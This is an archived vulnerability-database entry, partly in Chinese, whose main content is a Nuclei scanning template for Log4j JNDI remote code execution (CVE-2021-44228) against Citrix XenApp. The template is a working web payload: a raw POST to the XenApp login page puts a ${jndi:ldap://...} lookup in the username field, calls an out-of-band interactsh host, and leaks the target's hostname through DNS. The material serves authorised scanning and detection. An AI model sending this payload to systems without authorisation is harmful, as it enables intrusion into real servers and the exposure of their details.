---
title: 'citrix-xenapp-log4j-rce: Citrix XenApp - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: citrix
product: Citrix XenApp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/citrix-xenapp-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/iWICanlp7fD_75WEObjbqBjoW7bBhdogldAlLEIQRof2OJ3FpM10nhmR697VOk734T1cBKN0bRMWX8BZg4IMhifLd8OmE1rD0YWyXvfup93GILw18YYPqFVKd3PVbdKs
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/citrix-xenapp-log4j-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/citrix-xenapp-remote-code-execution-apache-log4j_22830
- https://support.citrix.com/article/CTX335705
- https://www.citrix.com/blogs/2021/12/13/guidance-for-reducing-apache-log4j-security-vulnerability-risk-with-citrix-waf/
- https://community.citrix.com/forums/topic/247645-citrix-products-affected-from-log4j-zero-day-vulnerability-cve-2021-44248/
---

# citrix-xenapp-log4j-rce: Citrix XenApp - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iWICanlp7fD_75WEObjbqBjoW7bBhdogldAlLEIQRof2OJ3FpM10nhmR697VOk734T1cBKN0bRMWX8BZg4IMhifLd8OmE1rD0YWyXvfup93GILw18YYPqFVKd3PVbdKs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Citrix XenApp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Citrix XenApp is susceptible to Log4j JNDI remote code execution. Citrix Virtual Apps is an application virtualization software produced by Citrix Systems that allows Windows applications to be accessed via individual devices from a shared server or cloud system.

## PoC

```yaml
id: citrix-xenapp-log4j-rce

info:
  name: Citrix XenApp - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Citrix XenApp is susceptible to Log4j JNDI remote code execution. Citrix Virtual Apps is an application virtualization software produced by Citrix Systems that allows Windows applications to be accessed via individual devices from a shared server or cloud system.
  reference:
    - https://support.citrix.com/article/CTX335705
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
    cpe: cpe:2.3:a:citrix:xenapp:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: html:"/citrix/xenapp"
    product: xenapp
    vendor: citrix
  tags: cve,cve2021,rce,jndi,log4j,citrix,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /Citrix/XenApp/auth/login.aspx HTTP/1.1
        Host: {{Hostname}}
        Cookie: WIClientInfo="clientConnSecure#false";
        Origin: {{RootURL}}
        Referer: {{RootURL}}/Citrix/XenApp/auth/login.aspx?CTX_MessageType=WARNING&CTX_MessageKey=NoUsableClientDetected
        Content-Type: application/x-www-form-urlencoded

        LoginType=Explicit&user=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}&password={{str}}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output

    extractors:
      - type: kval
        kval:
          - interactsh_ip # Print remote interaction IP in output

      - type: regex
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print injection point in output
        part: interactsh_request

      - type: regex
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output
        part: interactsh_request
# digest: 4a0a0047304502203849eb6e23041df823fbff989f68d248dda058dcf3a676ea29706a16536e454f022100dc97ad7931877164d1fd1fd2157e466bddb99b28db3a6fe08dbee613e88289a5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_citrix-xenapp-log4j-rce-citrix-xenapp-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_citrix-xenapp-log4j-rce-citrix-xenapp-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/citrix-xenapp-log4j-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/citrix-xenapp-remote-code-execution-apache-log4j_22830
- https://support.citrix.com/article/CTX335705
- https://www.citrix.com/blogs/2021/12/13/guidance-for-reducing-apache-log4j-security-vulnerability-risk-with-citrix-waf/
- https://community.citrix.com/forums/topic/247645-citrix-products-affected-from-log4j-zero-day-vulnerability-cve-2021-44248/
